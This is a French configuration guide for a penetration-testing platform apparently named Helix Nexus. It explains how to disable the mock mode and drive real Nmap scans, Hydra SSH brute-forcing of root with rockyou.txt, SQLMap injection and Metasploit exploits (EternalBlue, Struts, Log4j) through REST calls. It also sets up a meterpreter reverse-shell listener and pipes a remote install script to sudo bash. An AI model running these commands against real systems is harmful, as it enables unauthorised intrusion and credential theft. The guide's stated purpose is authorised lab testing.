# Configuration pour Attaques Réelles dans Helix Nexus

## ⚠️ AVERTISSEMENT CRITIQUE

**Ce guide explique comment configurer Helix Nexus pour exécuter de VRAIES attaques avec de VRAIS outils.**

**UTILISEZ UNIQUEMENT DANS :**
- ✅ Environnements de laboratoire isolés
- ✅ Tests d'intrusion avec autorisation écrite
- ✅ Machines virtuelles dédiées
- ✅ Réseaux de test complètement isolés

**INTERDICTIONS STRICTES :**
- ❌ Utilisation sur des systèmes de production
- ❌ Utilisation sur des systèmes sans autorisation
- ❌ Utilisation sur Internet public
- ❌ Utilisation sur des réseaux d'entreprise sans autorisation

---

## 📋 Prérequis

### Outils Requis

Installer les outils suivants sur votre système :

#### Linux (Kali/Debian/Ubuntu)
```bash
# Nmap
sudo apt update
sudo apt install -y nmap

# Hydra
sudo apt install -y hydra

# Metasploit Framework
curl https://raw.githubusercontent.com/rapid7/metasploit-omnibus/master/config/templates/metasploit-framework-wrappers/msfupdate.erb | sudo bash

# SQLMap
sudo apt install -y sqlmap

# Wordlists
sudo apt install -y wordlists
# Ou télécharger rockyou.txt
wget https://github.com/brannondorsey/naive-hashcat/releases/download/data/rockyou.txt
```

#### Windows
```powershell
# Installer via Chocolatey
choco install nmap
choco install hydra
# Metasploit nécessite une installation manuelle
# Télécharger depuis: https://www.metasploit.com/download
```

### Vérification des Outils

```bash
# Vérifier que les outils sont installés
nmap --version
hydra -h
msfconsole --version
sqlmap --version
```

---

## 🔧 Configuration de l'API

### Étape 1 : Installer les Dépendances Python

```bash
cd ui/api
pip install -r requirements.txt
# Ou installer manuellement
pip install fastapi uvicorn pydantic asyncio
```

### Étape 2 : Activer le Mode Réel

**Option A : Désactiver le Mode Mock dans le Frontend**

Éditer `ui/web/src/api/mock.ts` :
```typescript
export const MOCK_MODE = false;  // Changer de true à false
```

**Option B : Utiliser les Endpoints Réels**

Les nouveaux endpoints sont disponibles :
- `POST /real/exploit` - Exécuter une vraie attaque
- `POST /real/scan` - Exécuter un vrai scan

### Étape 3 : Démarrer l'API avec Support Réel

```bash
cd ui/api
python -m uvicorn main:app --reload --port 8000
```

---

## 🚀 Utilisation des Attaques Réelles

### Méthode 1 : Via l'Interface Web

1. **Désactiver le mode mock** (voir ci-dessus)
2. **Ouvrir "Exploit Lab"**
3. **Sélectionner un module**
4. **Entrer la cible**
5. **Cliquer sur "▶ Lancer"**

L'interface utilisera maintenant les outils réels au lieu des simulations.

### Méthode 2 : Via l'API REST

#### Exécuter un Scan Nmap Réel

```bash
curl -X POST http://localhost:8000/real/scan \
  -H "Content-Type: application/json" \
  -d '{"target": "10.10.10.100", "scan_type": "quick"}'
```

#### Exécuter une Attaque Brute Force Réelle

```bash
curl -X POST http://localhost:8000/real/exploit \
  -H "Content-Type: application/json" \
  -d '{
    "module_id": "brute-001",
    "target": "10.10.10.100:22",
    "username": "root",
    "wordlist": "/usr/share/wordlists/rockyou.txt"
  }'
```

#### Exécuter un Exploit Metasploit Réel

```bash
curl -X POST http://localhost:8000/real/exploit \
  -H "Content-Type: application/json" \
  -d '{
    "module_id": "msf-001",
    "target": "10.10.10.100",
    "lhost": "10.10.10.5",
    "lport": 4444
  }'
```

---

## 🛠️ Modules Implémentés

### Reconnaissance
- ✅ `recon-001`, `recon-002`, `recon-003` → **Nmap réel**

### Brute Force
- ✅ `brute-001` → **Hydra SSH réel**
- ✅ `brute-002` → **Hydra HTTP réel**

### Exploitation
- ✅ `msf-001` → **Metasploit EternalBlue réel**
- ✅ `msf-002` → **Metasploit Apache Struts réel**
- ✅ `msf-003` → **Metasploit Log4j réel**

### Web
- ✅ `custom-001` → **SQLMap injection SQL réelle**

---

## 📝 Configuration des Wordlists

### Emplacements par Défaut

**Linux** :
- `/usr/share/wordlists/rockyou.txt`
- `/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt`

**Windows** :
- `C:\wordlists\rockyou.txt`
- Créer le dossier et télécharger les wordlists

### Télécharger RockYou

```bash
# Linux
wget https://github.com/brannondorsey/naive-hashcat/releases/download/data/rockyou.txt
sudo mv rockyou.txt /usr/share/wordlists/

# Ou utiliser le wordlist de Kali
sudo apt install -y wordlists
```

---

## 🔐 Configuration Metasploit

### Initialiser la Base de Données

```bash
# Démarrer PostgreSQL
sudo systemctl start postgresql
sudo systemctl enable postgresql

# Initialiser Metasploit
msfdb init

# Vérifier
msfconsole -q
> db_status
```

### Configurer le Listener

Pour recevoir les reverse shells :

```bash
# Dans un terminal séparé
msfconsole -q
> use exploit/multi/handler
> set PAYLOAD windows/x64/meterpreter/reverse_tcp
> set LHOST 10.10.10.5
> set LPORT 4444
> exploit -j
```

---

## 🎯 Exemples d'Utilisation

### Exemple 1 : Scan Réel d'une VM

```python
import requests

# Scan Nmap réel
response = requests.post(
    "http://localhost:8000/real/scan",
    json={"target": "10.10.10.100", "scan_type": "full"}
)
result = response.json()

print(f"Ports ouverts: {result['open_ports']}")
print(f"Services: {result['services']}")
```

### Exemple 2 : Brute Force SSH Réel

```python
response = requests.post(
    "http://localhost:8000/real/exploit",
    json={
        "module_id": "brute-001",
        "target": "10.10.10.100:22",
        "username": "root",
        "wordlist": "/usr/share/wordlists/rockyou.txt"
    }
)
result = response.json()

if result.get("success"):
    creds = result.get("credentials")
    print(f"Credentials trouvés: {creds['username']}:{creds['password']}")
```

### Exemple 3 : Exploit Metasploit Réel

```python
response = requests.post(
    "http://localhost:8000/real/exploit",
    json={
        "module_id": "msf-001",
        "target": "10.10.10.100",
        "lhost": "10.10.10.5",
        "lport": 4444
    }
)
result = response.json()

if result.get("success"):
    session_id = result.get("session_id")
    print(f"Session établie: {session_id}")
```

---

## 🔒 Sécurité et Bonnes Pratiques

### 1. Isolation du Réseau

- ✅ Utiliser un réseau virtuel isolé
- ✅ Ne pas connecter à Internet
- ✅ Utiliser des machines virtuelles dédiées

### 2. Documentation

- ✅ Documenter toutes les attaques
- ✅ Enregistrer les logs
- ✅ Conserver les preuves

### 3. Limites

- ✅ Définir des timeouts raisonnables
- ✅ Limiter le nombre de tentatives
- ✅ Surveiller les ressources système

### 4. Audit

- ✅ Activer les logs système
- ✅ Enregistrer toutes les commandes
- ✅ Conserver un historique

---

## 🐛 Dépannage

### Problème : Outil non trouvé

**Solution** :
```bash
# Vérifier l'installation
which nmap
which hydra
which msfconsole

# Ajouter au PATH si nécessaire
export PATH=$PATH:/usr/local/bin
```

### Problème : Permissions insuffisantes

**Solution** :
```bash
# Certaines opérations nécessitent des privilèges
sudo nmap -sS target  # Scan SYN
sudo hydra ...        # Certains scans
```

### Problème : Timeout

**Solution** :
- Augmenter le timeout dans `executors.py`
- Utiliser des scans plus rapides
- Vérifier la connectivité réseau

---

## 📊 Monitoring

### Vérifier les Processus

```bash
# Voir les processus actifs
ps aux | grep nmap
ps aux | grep hydra
ps aux | grep msfconsole
```

### Logs

Les logs sont disponibles dans :
- Sortie de l'API (terminal)
- WebSocket events (interface web)
- Fichiers de log système

---

## ⚖️ Avertissement Final

**L'utilisation de ces outils sur des systèmes sans autorisation est ILLÉGALE.**

**Vous êtes seul responsable de l'utilisation de ces fonctionnalités.**

**Assurez-vous d'avoir :**
- ✅ Autorisation écrite explicite
- ✅ Environnement isolé
- ✅ Documentation complète
- ✅ Respect des lois locales

---

**Dernière mise à jour** : Configuration pour attaques réelles











